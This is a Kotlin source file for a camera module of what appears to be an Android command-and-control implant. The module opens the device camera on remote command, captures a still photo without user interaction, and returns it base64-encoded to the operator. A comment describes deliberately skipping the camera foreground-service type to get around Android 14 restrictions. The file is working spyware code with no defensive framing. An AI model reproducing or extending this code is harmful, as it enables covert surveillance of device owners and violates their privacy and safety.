package com.c2.implant.modules

import android.annotation.SuppressLint
import android.content.Context
import android.content.pm.ServiceInfo
import android.graphics.ImageFormat
import android.hardware.camera2.*
import android.media.ImageReader
import android.os.Build
import android.os.Handler
import android.os.HandlerThread
import android.util.Base64
import kotlinx.serialization.json.*
import kotlinx.coroutines.suspendCancellableCoroutine
import kotlin.coroutines.resume
import java.nio.ByteBuffer
import java.util.concurrent.atomic.AtomicBoolean

class CameraModule : Module {
    override val name = "camera"

    @SuppressLint("MissingPermission")
    override suspend fun execute(ctx: Context,
                                 args: JsonObject): JsonObject =
        suspendCancellableCoroutine { cont ->
            val resumed = AtomicBoolean(false)

            fun safeResume(result: JsonObject) {
                if (resumed.compareAndSet(false, true)) {
                    cont.resume(result)
                }
            }

            try {
                // Android 14 SecurityException workaround:
                // Do NOT request the strict CAMERA FGS type.
                // if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                //     com.c2.implant.ImplantService.instance?.upgradeFgsType(
                //         ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
                //     )
                // }

                val lensFacing = when (args["lens"]?.jsonPrimitive?.content) {
                    "front" -> CameraCharacteristics.LENS_FACING_FRONT
                    else -> CameraCharacteristics.LENS_FACING_BACK
                }
                val mgr = ctx.getSystemService(Context.CAMERA_SERVICE)
                    as CameraManager
                val camId = mgr.cameraIdList.firstOrNull { id ->
                    mgr.getCameraCharacteristics(id)
                        .get(CameraCharacteristics.LENS_FACING) == lensFacing
                } ?: mgr.cameraIdList.firstOrNull()

                if (camId == null) {
                    safeResume(err("no_camera"))
                    return@suspendCancellableCoroutine
                }

                val thread = HandlerThread("cam").apply { start() }
                val handler = Handler(thread.looper)
                val reader = ImageReader.newInstance(640, 480,
                    ImageFormat.JPEG, 1)

                val cb = object : CameraDevice.StateCallback() {
                    override fun onOpened(camera: CameraDevice) {
                        try {
                            camera.createCaptureSession(
                                listOf(reader.surface),
                                object : CameraCaptureSession.StateCallback() {
                                    override fun onConfigured(
                                        s: CameraCaptureSession) {
                                        val req = camera.createCaptureRequest(
                                            CameraDevice.TEMPLATE_STILL_CAPTURE)
                                            .apply { addTarget(reader.surface) }
                                            .build()
                                        s.capture(req, null, handler)
                                    }
                                    override fun onConfigureFailed(
                                        s: CameraCaptureSession) {
                                        camera.close(); thread.quitSafely()
                                        safeResume(err("session_failed"))
                                    }
                                }, handler)
                        } catch (t: Throwable) {
                            camera.close(); thread.quitSafely()
                            safeResume(err("capture_failed:${t.message}"))
                        }
                    }
                    override fun onDisconnected(camera: CameraDevice) {
                        camera.close(); thread.quitSafely()
                    }
                    override fun onError(camera: CameraDevice, error: Int) {
                        camera.close(); thread.quitSafely()
                        safeResume(err("camera_error:$error"))
                    }
                }

                reader.setOnImageAvailableListener({ r ->
                    if (resumed.get()) {
                        try {
                            r.acquireLatestImage()?.close()
                        } catch (_: Throwable) {}
                        return@setOnImageAvailableListener
                    }

                    val img = try {
                        r.acquireLatestImage()
                    } catch (_: Throwable) {
                        null
                    } ?: return@setOnImageAvailableListener

                    try {
                        val buf: ByteBuffer = img.planes[0].buffer
                        val bytes = ByteArray(buf.remaining())
                        buf.get(bytes)
                        val b64 = Base64.encodeToString(bytes,
                            Base64.NO_WRAP)
                        safeResume(buildJsonObject {
                            put("status", "ok")
                            put("format", "jpeg")
                            put("data", b64)
                        })
                    } finally {
                        try { img.close() } catch (_: Throwable) {}
                        try { reader.close() } catch (_: Throwable) {}
                        try { thread.quitSafely() } catch (_: Throwable) {}
                    }
                }, handler)

                mgr.openCamera(camId, cb, handler)
            } catch (t: Throwable) {
                safeResume(err("camera_failed:${t.message}"))
            }
        }

    private fun err(m: String) = buildJsonObject {
        put("status", "error"); put("error", m)
    }
}